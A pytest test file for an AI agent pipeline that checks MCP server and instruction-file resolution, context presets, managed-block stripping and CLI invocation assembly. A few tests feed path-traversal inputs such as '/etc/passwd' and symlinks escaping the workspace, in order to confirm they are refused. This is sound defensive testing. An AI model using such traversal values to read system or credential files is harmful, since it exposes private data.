# Copyright 2026 Dennis Logghe
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""REQ-PIPELINE-085: the MCP servers and instruction files an isolated pipeline loads back in."""

import json
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock

import jsonschema
import pytest
import yaml

import tests._helpers as h
from artalized_pipeline import agent_context, offered_context, runner
from artalized_pipeline.agent_context import (
    CONTEXT_PRESETS,
    AgentContextError,
    join_sections,
    render_context_sections,
    render_instruction_files,
    resolve_agent_context_files,
    resolve_context_sources,
    resolve_instruction_files,
    resolve_mcp_servers,
    strip_frontmatter,
    strip_managed_block,
    validate_context_source_names,
)
from artalized_pipeline.assistant_backends import claude_code
from artalized_pipeline.engine import (
    PipelineStartupError,
    load_pipeline_config,
    validate_pipeline_startup,
)
from artalized_pipeline.models import (
    AgentEnvironment,
    ContextMode,
    NodeType,
    PipelineConfig,
    PipelineNode,
    effective_agent_context_origin,
    effective_context_sources,
    effective_instruction_files,
    effective_mcp_servers,
    effective_optional_instruction_files,
)
from artalized_pipeline.repository_types import ReachScope


@pytest.fixture
def home(tmp_path, monkeypatch) -> Path:
    """An empty home directory so the developer's own ``~/.claude.json`` never leaks in."""
    home_dir = tmp_path / "home"
    home_dir.mkdir()
    monkeypatch.setenv("HOME", str(home_dir))
    return home_dir


@pytest.fixture
def workspace(tmp_path, home) -> Path:
    root = tmp_path / "workspace"
    root.mkdir()
    return root


def _write_workspace_servers(workspace: Path, servers: dict) -> None:
    (workspace / ".mcp.json").write_text(json.dumps({"mcpServers": servers}))


def _write_user_config(home: Path, config: dict) -> None:
    (home / ".claude.json").write_text(json.dumps(config))


def _write(workspace: Path, relative: str, text: str = "rule\n") -> Path:
    path = workspace / relative
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)
    return path


class TestResolveMcpServers:
    def test_only_the_declared_servers_are_returned(self, workspace):
        _write_workspace_servers(
            workspace, {"jira": {"command": "jira-mcp"}, "slack": {"command": "slack-mcp"}}
        )

        assert resolve_mcp_servers(("jira",), workspace) == {"jira": {"command": "jira-mcp"}}

    def test_user_servers_resolve_from_the_top_level_and_this_workspaces_project_entry(
        self, workspace, home
    ):
        _write_user_config(
            home,
            {
                "mcpServers": {"slack": {"command": "slack-mcp"}},
                "projects": {
                    str(workspace.resolve()): {"mcpServers": {"github": {"command": "gh-mcp"}}},
                    "/elsewhere": {"mcpServers": {"other": {"command": "other-mcp"}}},
                },
            },
        )

        assert resolve_mcp_servers(("slack", "github"), workspace) == {
            "slack": {"command": "slack-mcp"},
            "github": {"command": "gh-mcp"},
        }
        with pytest.raises(AgentContextError, match="'other' is not configured"):
            resolve_mcp_servers(("other",), workspace)

    def test_a_workspace_server_wins_over_a_same_named_user_server(self, workspace, home):
        _write_user_config(home, {"mcpServers": {"jira": {"command": "user-jira"}}})
        _write_workspace_servers(workspace, {"jira": {"command": "workspace-jira"}})

        assert resolve_mcp_servers(("jira",), workspace) == {"jira": {"command": "workspace-jira"}}

    def test_an_unconfigured_server_is_refused_by_name(self, workspace):
        _write_workspace_servers(workspace, {"jira": {"command": "jira-mcp"}})

        with pytest.raises(AgentContextError, match="mcp server 'slack' is not configured"):
            resolve_mcp_servers(("jira", "slack"), workspace)

    def test_the_engines_own_server_name_cannot_be_declared(self, workspace):
        _write_workspace_servers(workspace, {"artalized": {"command": "fake"}})

        with pytest.raises(AgentContextError, match="engine's own server"):
            resolve_mcp_servers(("artalized",), workspace)


class TestResolveInstructionFiles:
    def test_a_path_and_a_glob_resolve_sorted_and_de_duplicated(self, workspace):
        claude_md = _write(workspace, "CLAUDE.md")
        rule_b = _write(workspace, ".claude/rules/b.md")
        rule_a = _write(workspace, ".claude/rules/nested/a.md")
        _write(workspace, ".claude/rules/notes.txt")

        resolved = resolve_instruction_files(
            (".claude/rules/**/*.md", "CLAUDE.md", ".claude/rules/b.md"),
            ReachScope.for_workspace(workspace),
        )

        assert resolved == tuple(sorted(path.resolve() for path in (claude_md, rule_b, rule_a)))

    def test_an_entry_matching_nothing_is_refused_by_name(self, workspace):
        _write(workspace, "CLAUDE.md")

        with pytest.raises(AgentContextError, match="'AGENTS.md' matches no file"):
            resolve_instruction_files(
                ("CLAUDE.md", "AGENTS.md"), ReachScope.for_workspace(workspace)
            )

    @pytest.mark.parametrize("entry", ["/etc/passwd", "../outside.md", "docs/../../outside.md"])
    def test_an_entry_naming_a_location_outside_the_workspace_is_refused(self, workspace, entry):
        with pytest.raises(AgentContextError, match="workspace-relative"):
            resolve_instruction_files((entry,), ReachScope.for_workspace(workspace))

    def test_a_match_that_resolves_outside_the_workspace_is_refused(self, workspace, tmp_path):
        outside = tmp_path / "outside.md"
        outside.write_text("secret\n")
        (workspace / "linked.md").symlink_to(outside)

        with pytest.raises(AgentContextError, match="resolves outside the workspace"):
            resolve_instruction_files(("*.md",), ReachScope.for_workspace(workspace))

    def test_rendered_content_names_each_file_and_holds_nothing_else(self, workspace):
        _write(workspace, "CLAUDE.md", "Use tabs.\n")
        _write(workspace, ".claude/rules/py.md", "Type hints.\n")

        rendered = render_instruction_files(
            resolve_instruction_files(
                ("CLAUDE.md", ".claude/rules/*.md"), ReachScope.for_workspace(workspace)
            ),
            workspace,
        )

        assert rendered == "# .claude/rules/py.md\n\nType hints.\n\n\n# CLAUDE.md\n\nUse tabs.\n"


def _relative(workspace: Path, paths) -> list[str]:
    return [path.relative_to(workspace.resolve()).as_posix() for path in paths]


class TestContextPresets:
    """REQ-PIPELINE-124: named presets resolve leniently next to the strict entries."""

    def test_each_preset_resolves_to_its_files(self, workspace):
        _write(workspace, "CLAUDE.md")
        _write(workspace, ".claude/CLAUDE.md")
        _write(workspace, "CLAUDE.local.md")
        _write(workspace, ".claude/rules/a.md")
        _write(workspace, ".claude/rules/a/b.md")
        _write(workspace, ".claude/rules/notes.txt")

        sources = {
            source.source: _relative(workspace, source.files)
            for source in resolve_context_sources(
                tuple(CONTEXT_PRESETS), ReachScope.for_workspace(workspace)
            )
        }

        assert sources == {
            "preset:project_memory": [".claude/CLAUDE.md", "CLAUDE.md"],
            "preset:local_memory": ["CLAUDE.local.md"],
            "preset:rules": [".claude/rules/a/b.md", ".claude/rules/a.md"],
        }

    def test_a_missing_preset_file_loads_nothing_and_raises_nothing(self, workspace):
        sources = resolve_context_sources(
            ("project_memory", "rules"), ReachScope.for_workspace(workspace)
        )

        assert [(source.source, source.files, source.skipped) for source in sources] == [
            ("preset:project_memory", (), ()),
            ("preset:rules", (), ()),
        ]

    def test_an_unmatched_explicit_entry_still_raises(self, workspace):
        with pytest.raises(AgentContextError, match="matches no file"):
            resolve_agent_context_files(
                ("project_memory",), ("docs/missing.md",), ReachScope.for_workspace(workspace)
            )

    def test_an_unknown_preset_name_names_it_and_the_known_presets(self, workspace):
        with pytest.raises(AgentContextError) as raised:
            resolve_context_sources(("user_memory",), ReachScope.for_workspace(workspace))

        assert str(raised.value) == (
            "context source 'user_memory' is not a known preset; "
            "known presets: project_memory, local_memory, rules"
        )

    def test_validation_accepts_every_known_preset(self):
        validate_context_source_names(tuple(CONTEXT_PRESETS))

    def test_no_preset_reaches_outside_the_workspace(self):
        for patterns in CONTEXT_PRESETS.values():
            for pattern in patterns:
                assert not pattern.startswith(("/", "~")) and ".." not in pattern

    def test_a_preset_and_an_explicit_entry_list_a_shared_file_once(self, workspace):
        _write(workspace, "CLAUDE.md")
        _write(workspace, "docs/guide.md")

        resolved = resolve_agent_context_files(
            ("project_memory",), ("docs/guide.md", "CLAUDE.md"), ReachScope.for_workspace(workspace)
        )

        assert _relative(workspace, [file.path for file in resolved.files]) == [
            "CLAUDE.md",
            "docs/guide.md",
        ]
        claude, guide = resolved.files
        assert claude.sources == ("preset:project_memory", "file:CLAUDE.md")
        assert claude.strip_managed is True
        assert guide.sources == ("file:docs/guide.md",)
        assert guide.strip_managed is False

    def test_sources_follow_canonical_preset_order_regardless_of_declaration(self, workspace):
        _write(workspace, "CLAUDE.md")
        _write(workspace, ".claude/rules/a.md")

        resolved = resolve_agent_context_files(
            ("rules", "project_memory"), (), ReachScope.for_workspace(workspace)
        )

        assert [source.source for source in resolved.sources] == [
            "preset:project_memory",
            "preset:rules",
        ]

    def test_a_preset_symlink_outside_the_workspace_is_skipped_not_refused(
        self, workspace, tmp_path
    ):
        outside = tmp_path / "outside.md"
        outside.write_text("secret\n")
        (workspace / "CLAUDE.md").symlink_to(outside)

        (source,) = resolve_context_sources(
            ("project_memory",), ReachScope.for_workspace(workspace)
        )

        assert source.files == ()
        assert [(match.path, match.reason) for match in source.skipped] == [
            ("CLAUDE.md", "resolves_outside_workspace")
        ]

    def test_an_explicit_entry_matching_the_same_escaping_symlink_still_raises(
        self, workspace, tmp_path
    ):
        outside = tmp_path / "outside.md"
        outside.write_text("secret\n")
        (workspace / "CLAUDE.md").symlink_to(outside)

        with pytest.raises(AgentContextError, match="resolves outside the workspace"):
            resolve_agent_context_files(
                ("project_memory",), ("CLAUDE.md",), ReachScope.for_workspace(workspace)
            )

    def test_a_preset_symlink_inside_the_workspace_is_loaded(self, workspace):
        target = _write(workspace, "docs/real.md")
        (workspace / "CLAUDE.md").symlink_to(target)

        (source,) = resolve_context_sources(
            ("project_memory",), ReachScope.for_workspace(workspace)
        )

        assert _relative(workspace, source.files) == ["CLAUDE.md"]


MANAGED_START = "<!-- >>> some-tool managed >>> -->"
MANAGED_END = "<!-- <<< some-tool managed <<< -->"
BLOCK = f"{MANAGED_START}\nmanaged line\n{MANAGED_END}\n"


class TestStripManagedBlock:
    def test_one_pair_is_removed_with_its_marker_lines(self):
        text, note = strip_managed_block(f"before\n{BLOCK}after\n")

        assert (text, note) == ("before\nafter\n", "managed_block_excluded")

    def test_every_pair_is_removed(self):
        text, note = strip_managed_block(f"a\n{BLOCK}b\n{BLOCK}c\n")

        assert (text, note) == ("a\nb\nc\n", "managed_block_excluded")

    def test_text_without_a_marker_is_unchanged_and_carries_no_note(self):
        assert strip_managed_block("plain\n") == ("plain\n", None)

    @pytest.mark.parametrize(
        "text",
        [
            f"keep\n{MANAGED_START}\ndangling\n",
            f"keep\n{MANAGED_END}\n",
            f"{MANAGED_END}\nmiddle\n{MANAGED_START}\n",
        ],
        ids=["start-only", "end-only", "end-before-start"],
    )
    def test_an_unpaired_marker_leaves_the_whole_text_with_a_note(self, text):
        assert strip_managed_block(text) == (text, "unpaired_managed_marker")

    def test_an_unpaired_marker_after_a_complete_pair_still_keeps_everything(self):
        text = f"{BLOCK}tail\n{MANAGED_START}\n"

        assert strip_managed_block(text) == (text, "unpaired_managed_marker")

    def test_markers_with_trailing_whitespace_still_match(self):
        text, note = strip_managed_block(f"{MANAGED_START}  \nx\n{MANAGED_END}\r\nrest\n")

        assert (text, note) == ("rest\n", "managed_block_excluded")


class TestRenderContextSections:
    def test_one_heading_per_file_with_managed_content_absent(self, workspace):
        _write(workspace, "CLAUDE.md", f"Use tabs.\n{BLOCK}Keep tests.\n")
        _write(workspace, "CLAUDE.local.md", f"{BLOCK}Local note.\n")

        sections = render_context_sections(
            resolve_agent_context_files(
                ("project_memory", "local_memory"), (), ReachScope.for_workspace(workspace)
            ),
            workspace,
        )

        assert [section.path for section in sections] == ["CLAUDE.local.md", "CLAUDE.md"]
        assert [section.note for section in sections] == [
            "managed_block_excluded",
            "managed_block_excluded",
        ]
        rendered = join_sections(sections)
        assert "managed line" not in rendered
        assert "Use tabs." in rendered and "Keep tests." in rendered and "Local note." in rendered
        assert rendered.count("# CLAUDE.md\n") == 1

    def test_a_rules_file_containing_the_marker_text_is_not_stripped(self, workspace):
        _write(workspace, ".claude/rules/x.md", BLOCK)

        (section,) = render_context_sections(
            resolve_agent_context_files(("rules",), (), ReachScope.for_workspace(workspace)),
            workspace,
        )

        assert "managed line" in section.text
        assert section.note is None

    def test_overlapping_preset_strips_a_file_an_explicit_entry_also_names(self, workspace):
        _write(workspace, "CLAUDE.md", f"{BLOCK}Body.\n")

        (section,) = render_context_sections(
            resolve_agent_context_files(
                ("project_memory",), ("CLAUDE.md",), ReachScope.for_workspace(workspace)
            ),
            workspace,
        )

        assert section.text == "# CLAUDE.md\n\nBody.\n"
        assert section.sources == ("preset:project_memory", "file:CLAUDE.md")

    def test_an_explicit_entry_alone_keeps_the_managed_block(self, workspace):
        _write(workspace, "CLAUDE.md", f"{BLOCK}Body.\n")

        rendered = join_sections(
            render_context_sections(
                resolve_agent_context_files(
                    (), ("CLAUDE.md",), ReachScope.for_workspace(workspace)
                ),
                workspace,
            )
        )

        assert rendered == f"# CLAUDE.md\n\n{BLOCK}Body.\n"

    def test_a_files_only_declaration_renders_byte_identical_to_the_legacy_path(self, workspace):
        _write(workspace, "CLAUDE.md", "Use tabs.\n")
        _write(workspace, ".claude/rules/py.md", "Type hints.\n")
        entries = ("CLAUDE.md", ".claude/rules/*.md")

        legacy = render_instruction_files(
            resolve_instruction_files(entries, ReachScope.for_workspace(workspace)), workspace
        )
        sectioned = join_sections(
            render_context_sections(
                resolve_agent_context_files((), entries, ReachScope.for_workspace(workspace)),
                workspace,
            )
        )

        assert sectioned == legacy


def _agent(**fields) -> dict:
    return {"type": "agent", "contract": "c.impl", **fields}


def _pipeline(workspace: Path, nodes: dict, ai_tool: str = "claude", **pipeline_fields) -> Path:
    h.write_contract(workspace, "c.impl")
    h.write_model_mapping(workspace)
    h.write_binding(workspace, "test-pipeline", "default", {"c.impl": "c.impl"}, ai_tool=ai_tool)
    return h.write_pipeline(workspace, h.minimal_pipeline(nodes, **pipeline_fields))


class TestParsing:
    def test_pipeline_and_node_lists_are_parsed_and_a_node_value_replaces_the_default(
        self, workspace
    ):
        path = _pipeline(
            workspace,
            {
                "inherits": _agent(),
                "replaces": _agent(mcp_servers=[], instruction_files=["AGENTS.md"]),
            },
            agent_environment="isolated",
            mcp_servers=["jira"],
            instruction_files=["CLAUDE.md"],
        )

        config = load_pipeline_config(path)
        nodes = {node.id: node for node in config.nodes}

        assert effective_mcp_servers(config, nodes["inherits"]) == ("jira",)
        assert effective_instruction_files(config, nodes["inherits"]) == ("CLAUDE.md",)
        assert effective_mcp_servers(config, nodes["replaces"]) == ()
        assert effective_instruction_files(config, nodes["replaces"]) == ("AGENTS.md",)

    @pytest.mark.parametrize("key", ["mcp_servers", "instruction_files"])
    def test_a_non_list_pipeline_value_is_refused(self, workspace, key):
        path = _pipeline(workspace, {"step": _agent()}, **{key: "jira"})

        with pytest.raises(PipelineStartupError, match=f"'{key}' must be a list"):
            load_pipeline_config(path)

    @pytest.mark.parametrize("key", ["mcp_servers", "instruction_files"])
    def test_a_node_type_that_invokes_no_ai_tool_is_refused(self, workspace, key):
        path = _pipeline(workspace, {"step": {"type": "script", "script": "run.sh", key: ["x"]}})

        with pytest.raises(PipelineStartupError, match=f"'{key}' is only valid on nodes"):
            load_pipeline_config(path)


class TestContextSourcesParsing:
    def test_pipeline_and_node_presets_parse_and_a_node_value_replaces_the_default(self, workspace):
        path = _pipeline(
            workspace,
            {
                "inherits": _agent(),
                "replaces": _agent(context_sources=["rules"]),
                "none": _agent(context_sources=[]),
            },
            agent_environment="isolated",
            context_sources=["project_memory", "local_memory"],
        )

        config = load_pipeline_config(path)
        nodes = {node.id: node for node in config.nodes}

        assert config.context_sources == ("project_memory", "local_memory")
        assert effective_context_sources(config, nodes["inherits"]) == (
            "project_memory",
            "local_memory",
        )
        assert effective_context_sources(config, nodes["replaces"]) == ("rules",)
        assert effective_context_sources(config, nodes["none"]) == ()

    def test_no_declaration_leaves_the_value_absent(self, workspace):
        path = _pipeline(workspace, {"step": _agent()}, agent_environment="isolated")

        config = load_pipeline_config(path)

        assert config.context_sources is None
        assert effective_context_sources(config, config.nodes[0]) is None

    def test_a_duplicated_preset_is_accepted_and_de_duplicated_in_order(self, workspace):
        path = _pipeline(
            workspace,
            {"step": _agent(context_sources=["rules", "project_memory", "rules"])},
            agent_environment="isolated",
        )

        config = load_pipeline_config(path)

        assert config.nodes[0].context_sources == ("rules", "project_memory")

    @pytest.mark.parametrize("ai_tool", ["claude", "mock"])
    def test_an_unknown_preset_is_refused_at_startup_naming_the_node(self, workspace, ai_tool):
        path = _pipeline(
            workspace,
            {"step": _agent(context_sources=["secrets"])},
            ai_tool=ai_tool,
            agent_environment="isolated",
        )

        with pytest.raises(
            PipelineStartupError,
            match="node 'step': context source 'secrets' is not a known preset",
        ):
            validate_pipeline_startup(workspace, path)

    def test_an_unknown_pipeline_level_preset_is_refused_naming_the_pipeline(self, workspace):
        path = _pipeline(
            workspace, {"step": _agent()}, agent_environment="isolated", context_sources=["x"]
        )

        with pytest.raises(
            PipelineStartupError, match="pipeline: context source 'x' is not a known preset"
        ):
            load_pipeline_config(path)

    def test_a_non_list_value_is_refused(self, workspace):
        path = _pipeline(workspace, {"step": _agent()}, context_sources="rules")

        with pytest.raises(PipelineStartupError, match="'context_sources' must be a list"):
            load_pipeline_config(path)

    def test_a_node_type_that_invokes_no_ai_tool_is_refused(self, workspace):
        path = _pipeline(
            workspace,
            {"step": {"type": "script", "script": "run.sh", "context_sources": ["rules"]}},
        )

        with pytest.raises(PipelineStartupError, match="'context_sources' is only valid on nodes"):
            load_pipeline_config(path)

    def test_a_preset_matching_no_file_starts_while_an_unmatched_instruction_file_is_refused(
        self, workspace
    ):
        lenient = _pipeline(
            workspace,
            {"step": _agent()},
            agent_environment="isolated",
            context_sources=["project_memory"],
        )

        validate_pipeline_startup(workspace, lenient)

        strict = _pipeline(
            workspace,
            {"step": _agent()},
            agent_environment="isolated",
            context_sources=["project_memory"],
            instruction_files=["CLAUDE.md"],
        )
        with pytest.raises(PipelineStartupError, match="instruction file 'CLAUDE.md'"):
            validate_pipeline_startup(workspace, strict)


class TestStartupResolution:
    def test_resolvable_declarations_start(self, workspace):
        _write_workspace_servers(workspace, {"jira": {"command": "jira-mcp"}})
        _write(workspace, "CLAUDE.md")
        path = _pipeline(
            workspace,
            {"step": _agent()},
            agent_environment="isolated",
            mcp_servers=["jira"],
            instruction_files=["CLAUDE.md"],
        )

        validate_pipeline_startup(workspace, path)

    def test_an_unconfigured_server_is_refused_at_startup_naming_node_and_server(self, workspace):
        path = _pipeline(
            workspace, {"step": _agent(mcp_servers=["slack"])}, agent_environment="isolated"
        )

        with pytest.raises(PipelineStartupError, match="node 'step': mcp server 'slack'"):
            validate_pipeline_startup(workspace, path)

    def test_an_unmatched_instruction_file_is_refused_at_startup(self, workspace):
        path = _pipeline(
            workspace, {"step": _agent()}, agent_environment="isolated", instruction_files=["*.md"]
        )

        with pytest.raises(PipelineStartupError, match="node 'step': instruction file '\\*.md'"):
            validate_pipeline_startup(workspace, path)

    def test_an_unconfigured_server_and_an_unmatched_file_are_both_reported(self, workspace):
        path = _pipeline(
            workspace,
            {"step": _agent()},
            agent_environment="isolated",
            mcp_servers=["slack"],
            instruction_files=["CLAUDE.md"],
        )

        with pytest.raises(PipelineStartupError) as refusal:
            validate_pipeline_startup(workspace, path)

        assert "node 'step': mcp server 'slack'" in str(refusal.value)
        assert "node 'step': instruction file 'CLAUDE.md'" in str(refusal.value)

    def test_a_node_replacing_the_default_with_nothing_skips_its_resolution(self, workspace):
        path = _pipeline(
            workspace,
            {"step": _agent(mcp_servers=[], instruction_files=[])},
            agent_environment="isolated",
            mcp_servers=["unconfigured"],
            instruction_files=["missing.md"],
        )

        validate_pipeline_startup(workspace, path)


# An ambient pipeline states its reason (REQ-PIPELINE-117); isolation is the default.
_AMBIENT = {
    "agent_environment": "ambient",
    "agent_environment_reason": "Its node needs a project skill that isolation removes.",
}


def _declared(key: str) -> list[str]:
    """A syntactically valid declaration of ``key`` (presets are a closed vocabulary)."""
    return ["rules"] if key == "context_sources" else ["x"]


class TestStartupRefusals:
    @pytest.mark.parametrize("key", ["mcp_servers", "instruction_files", "context_sources"])
    def test_a_pipeline_level_declaration_on_an_ambient_pipeline_is_refused(self, workspace, key):
        path = _pipeline(workspace, {"step": _agent()}, **_AMBIENT, **{key: _declared(key)})

        with pytest.raises(
            PipelineStartupError,
            match=f"pipeline 'test-pipeline': '{key}' is only valid alongside 'agent_environment: isolated'",
        ):
            validate_pipeline_startup(workspace, path)

    @pytest.mark.parametrize("key", ["mcp_servers", "instruction_files", "context_sources"])
    def test_a_node_level_declaration_on_an_ambient_pipeline_is_refused(self, workspace, key):
        path = _pipeline(workspace, {"step": _agent(**{key: _declared(key)})}, **_AMBIENT)

        with pytest.raises(
            PipelineStartupError,
            match=f"node 'step': '{key}' is only valid alongside 'agent_environment: isolated'",
        ):
            validate_pipeline_startup(workspace, path)

    @pytest.mark.parametrize("key", ["mcp_servers", "instruction_files", "context_sources"])
    def test_a_real_ai_tool_without_session_control_is_refused_naming_the_node(
        self, workspace, key
    ):
        path = _pipeline(
            workspace,
            {"step": _agent()},
            ai_tool="other-cli",
            agent_environment="isolated",
            **{key: _declared(key)},
        )

        with h.register_cli_double("other-cli"):
            with pytest.raises(
                PipelineStartupError,
                match=f"node 'step': '{key}' is only valid for ai_tool 'claude'",
            ):
                validate_pipeline_startup(workspace, path)

    def test_a_stand_in_ai_tool_loads_nothing_and_starts(self, workspace):
        path = _pipeline(
            workspace,
            {"step": _agent()},
            ai_tool="noop",
            agent_environment="isolated",
            mcp_servers=["unconfigured"],
            instruction_files=["missing.md"],
        )

        validate_pipeline_startup(workspace, path)


def _capture_invocation(monkeypatch, stdout: str) -> list[dict]:
    """Record each AI-tool argv plus the files it names, read while they still exist."""
    captured: list[dict] = []

    def snapshot(cmd) -> None:
        argv = list(cmd)
        mcp_config = json.loads(Path(argv[argv.index("--mcp-config") + 1]).read_text())
        prompt_file = (
            Path(argv[argv.index("--append-system-prompt-file") + 1]).read_text()
            if "--append-system-prompt-file" in argv
            else None
        )
        captured.append({"argv": argv, "mcp_config": mcp_config, "system_prompt": prompt_file})

    async def spawn(cmd, policy=None, **kwargs):
        # Agent nodes are always parsed from a spawned stream.
        snapshot(cmd)
        proc = MagicMock(returncode=0, pid=None)
        proc.stdout.readline = AsyncMock(side_effect=[stdout.encode(), b""])
        proc.stderr.readline = AsyncMock(return_value=b"")
        proc.wait = AsyncMock(return_value=0)
        return proc

    def run_blocking(cmd, policy=None, **kwargs):
        # Logic nodes keep their blocking launch.
        snapshot(cmd)
        return MagicMock(returncode=0, stdout=stdout, stderr="")

    monkeypatch.setattr("artalized_pipeline.runner.spawn_extension", spawn)
    monkeypatch.setattr("artalized_pipeline.runner.run_extension", run_blocking)
    return captured


def _allowed(argv: list[str]) -> list[str]:
    return argv[argv.index("--allowedTools") + 1].split(",")


@pytest.fixture
def declared_workspace(workspace) -> Path:
    _write_workspace_servers(
        workspace, {"jira": {"command": "jira-mcp"}, "slack": {"command": "slack-mcp"}}
    )
    _write(workspace, "CLAUDE.md", "Project rules.\n")
    _write(workspace, "AGENTS.md", "Not declared.\n")
    return workspace


def _isolated_config(node: PipelineNode, **fields) -> PipelineConfig:
    return PipelineConfig(
        id="p",
        nodes=[node],
        ai_tool="claude",
        streaming=False,
        agent_environment=AgentEnvironment.ISOLATED,
        mcp_servers=("jira",),
        instruction_files=("CLAUDE.md",),
        **fields,
    )


class TestInvocationAssembly:
    def test_an_agent_invocation_loads_exactly_the_declared_servers_and_files(
        self, declared_workspace, monkeypatch
    ):
        captured = _capture_invocation(monkeypatch, '{"result":"ok","session_id":"s1"}')
        node = PipelineNode(id="work", type=NodeType.AGENT, prompt="do the work")

        runner.execute_agent_node(node, _isolated_config(node), declared_workspace, {}, "p")

        invocation = captured[0]
        assert set(invocation["mcp_config"]["mcpServers"]) == {"artalized", "jira"}
        assert invocation["mcp_config"]["mcpServers"]["jira"] == {"command": "jira-mcp"}
        assert "--strict-mcp-config" in invocation["argv"]
        assert "mcp__jira" in _allowed(invocation["argv"])
        assert "mcp__slack" not in _allowed(invocation["argv"])
        assert invocation["system_prompt"] == "# CLAUDE.md\n\nProject rules.\n"

    def test_a_resumed_agent_session_still_carries_the_instruction_files(
        self, declared_workspace, monkeypatch
    ):
        captured = _capture_invocation(monkeypatch, '{"result":"ok","session_id":"s2"}')
        node = PipelineNode(
            id="work", type=NodeType.AGENT, prompt="continue", context=ContextMode.SHARED
        )

        runner.execute_agent_node(
            node,
            _isolated_config(node),
            declared_workspace,
            {},
            "p",
            predecessor_session_id="s1",
        )

        assert "--resume" in captured[0]["argv"]
        assert captured[0]["system_prompt"] == "# CLAUDE.md\n\nProject rules.\n"

    def test_a_node_replacing_the_defaults_with_nothing_loads_nothing_declared(
        self, declared_workspace, monkeypatch
    ):
        captured = _capture_invocation(monkeypatch, '{"result":"ok","session_id":"s1"}')
        node = PipelineNode(
            id="work", type=NodeType.AGENT, prompt="do", mcp_servers=(), instruction_files=()
        )

        runner.execute_agent_node(node, _isolated_config(node), declared_workspace, {}, "p")

        assert set(captured[0]["mcp_config"]["mcpServers"]) == {"artalized"}
        assert "--append-system-prompt-file" not in captured[0]["argv"]

    def test_a_logic_invocation_loads_the_declared_servers_and_files(
        self, declared_workspace, monkeypatch
    ):
        captured = _capture_invocation(monkeypatch, '{"result":"yes"}')
        node = PipelineNode(
            id="decide",
            type=NodeType.AGENT_ROUTER,
            additional_context="is it good",
            mcp_servers=("slack",),
        )

        runner.execute_agent_router_node(
            node=node,
            pipeline_config=_isolated_config(node),
            workspace_root=declared_workspace,
            model_mapping={},
            pipeline_id="p",
            branch_keys=["yes", "no"],
        )

        assert set(captured[0]["mcp_config"]["mcpServers"]) == {"artalized", "slack"}
        assert "mcp__slack" in _allowed(captured[0]["argv"])
        assert captured[0]["system_prompt"] == "# CLAUDE.md\n\nProject rules.\n"

    def test_a_file_sourced_agent_invocation_loads_the_declared_servers_and_files(
        self, declared_workspace, monkeypatch
    ):
        (declared_workspace / "task.md").write_text("echo hi", encoding="utf-8")
        captured = _capture_invocation(monkeypatch, '{"result":"ok","session_id":"s1"}')
        node = PipelineNode(
            id="ctx",
            type=NodeType.AGENT,
            prompt_file="task.md",
            additional_context="look",
        )

        runner.execute_agent_node(node, _isolated_config(node), declared_workspace, {}, "p")

        assert set(captured[0]["mcp_config"]["mcpServers"]) == {"artalized", "jira"}
        assert captured[0]["system_prompt"] == "# CLAUDE.md\n\nProject rules.\n"

    def test_an_ambient_invocation_adds_nothing(self, declared_workspace, monkeypatch):
        captured = _capture_invocation(monkeypatch, '{"result":"ok","session_id":"s1"}')
        node = PipelineNode(id="work", type=NodeType.AGENT, prompt="do the work")
        config = PipelineConfig(id="p", nodes=[node], ai_tool="claude", streaming=False)

        runner.execute_agent_node(node, config, declared_workspace, {}, "p")

        assert set(captured[0]["mcp_config"]["mcpServers"]) == {"artalized"}
        assert "--append-system-prompt-file" not in captured[0]["argv"]


def _preset_config(node: PipelineNode, **fields) -> PipelineConfig:
    return PipelineConfig(
        id="p",
        nodes=[node],
        ai_tool="claude",
        streaming=False,
        agent_environment=AgentEnvironment.ISOLATED,
        **fields,
    )


@pytest.fixture
def preset_workspace(workspace) -> Path:
    _write(workspace, "CLAUDE.md", "Project memory.\n")
    _write(workspace, "CLAUDE.local.md", "Local memory.\n")
    _write(workspace, ".claude/rules/b.md", "Rule b.\n")
    _write(workspace, ".claude/rules/a.md", "Rule a.\n")
    _write(workspace, "docs/extra.md", "Extra.\n")
    return workspace


_ALL_PRESETS_SECTIONS = (
    "# .claude/rules/a.md\n\nRule a.\n\n\n"
    "# .claude/rules/b.md\n\nRule b.\n\n\n"
    "# CLAUDE.local.md\n\nLocal memory.\n\n\n"
    "# CLAUDE.md\n\nProject memory.\n\n\n"
    "# docs/extra.md\n\nExtra.\n"
)


class TestContextPresetAssembly:
    def test_presets_and_an_explicit_entry_load_each_file_once_sorted(
        self, preset_workspace, monkeypatch
    ):
        captured = _capture_invocation(monkeypatch, '{"result":"ok","session_id":"s1"}')
        node = PipelineNode(
            id="work",
            type=NodeType.AGENT,
            prompt="do",
            context_sources=("project_memory", "local_memory", "rules"),
            instruction_files=("CLAUDE.md", "docs/extra.md"),
        )

        runner.execute_agent_node(node, _preset_config(node), preset_workspace, {}, "p")

        assert captured[0]["system_prompt"] == _ALL_PRESETS_SECTIONS

    def test_a_resumed_session_carries_the_presets_too(self, preset_workspace, monkeypatch):
        captured = _capture_invocation(monkeypatch, '{"result":"ok","session_id":"s2"}')
        node = PipelineNode(
            id="work",
            type=NodeType.AGENT,
            prompt="go on",
            context=ContextMode.SHARED,
            context_sources=("project_memory",),
        )

        runner.execute_agent_node(
            node, _preset_config(node), preset_workspace, {}, "p", predecessor_session_id="s1"
        )

        assert "--resume" in captured[0]["argv"]
        assert captured[0]["system_prompt"] == "# CLAUDE.md\n\nProject memory.\n"

    def test_logic_and_file_sourced_agent_invocations_load_presets(
        self, preset_workspace, monkeypatch
    ):
        (preset_workspace / "task.md").write_text("echo hi", encoding="utf-8")
        captured = _capture_invocation(monkeypatch, '{"result":"yes"}')
        logic = PipelineNode(
            id="decide",
            type=NodeType.AGENT_ROUTER,
            additional_context="ok?",
            context_sources=("local_memory",),
        )
        agent = PipelineNode(
            id="ctx",
            type=NodeType.AGENT,
            prompt_file="task.md",
            additional_context="look",
            context_sources=("local_memory",),
        )

        runner.execute_agent_router_node(
            node=logic,
            pipeline_config=_preset_config(logic),
            workspace_root=preset_workspace,
            model_mapping={},
            pipeline_id="p",
            branch_keys=["yes", "no"],
        )
        runner.execute_agent_node(agent, _preset_config(agent), preset_workspace, {}, "p")

